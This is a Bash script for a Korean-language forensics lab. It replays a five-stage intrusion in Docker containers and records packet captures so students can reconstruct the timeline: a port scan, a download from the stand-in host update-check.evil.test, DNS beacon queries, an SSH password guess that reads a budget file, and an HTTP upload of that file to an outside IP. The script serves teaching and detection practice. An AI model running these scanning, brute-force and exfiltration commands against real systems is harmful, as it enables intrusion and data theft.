#!/usr/bin/env bash
# 실습 9: 다섯 단계 침투 시나리오를 실습실 안에서 재생하고 패킷을 남긴다.
# 학생은 이 스크립트 내용을 보지 않고 captures/ch09 의 PCAP·로그만으로 타임라인을 재구성한다.
# (교수자가 미리 돌려 PCAP을 나눠 줘도 된다)
#   bash labs/ch09/intrusion.sh
cd "$(dirname "$0")/../.."
x() { docker compose exec -T "$@"; }
mkdir -p captures/ch09
( x router sh -c 'timeout 120 tcpdump -U -ni mon0 -w /captures/ch09/intrusion.pcap' >/dev/null 2>&1 & )
( x pc sh -c 'timeout 120 tcpdump -U -ni eth0 -w /captures/ch09/pc-eth0.pcap' >/dev/null 2>&1 & )
sleep 3
echo "단계 1"; x attacker nmap -sS -Pn -T4 --top-ports 50 198.51.100.10-12 >/dev/null 2>&1
sleep 5
echo "단계 2"; x pc curl -s --noproxy '*' -o /tmp/update.sh http://update-check.evil.test/update.sh
sleep 5
echo "단계 3"; for i in 1 2 3 4 5 6; do x pc dig +short TXT "c$i-$(head -c6 /dev/urandom | od -An -tx1 | tr -d ' \n').update-check.evil.test" >/dev/null; sleep 2; done
sleep 3
echo "단계 4"; x pc sh -c 'for p in 123456 password lab-only-2027; do sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 student@10.20.30.20 "cat /lab/config/internal/files/budget-2027.txt" > /tmp/loot.txt 2>/dev/null && break; done'
sleep 5
echo "단계 5"; x pc curl -s --noproxy '*' -o /dev/null --data-binary @/tmp/loot.txt http://203.0.113.20/upload
sleep 5
x router pkill -f "tcpdump -U -ni mon0" ; x pc pkill -f "tcpdump -U -ni eth0"; sleep 2
echo "완료: captures/ch09/intrusion.pcap"
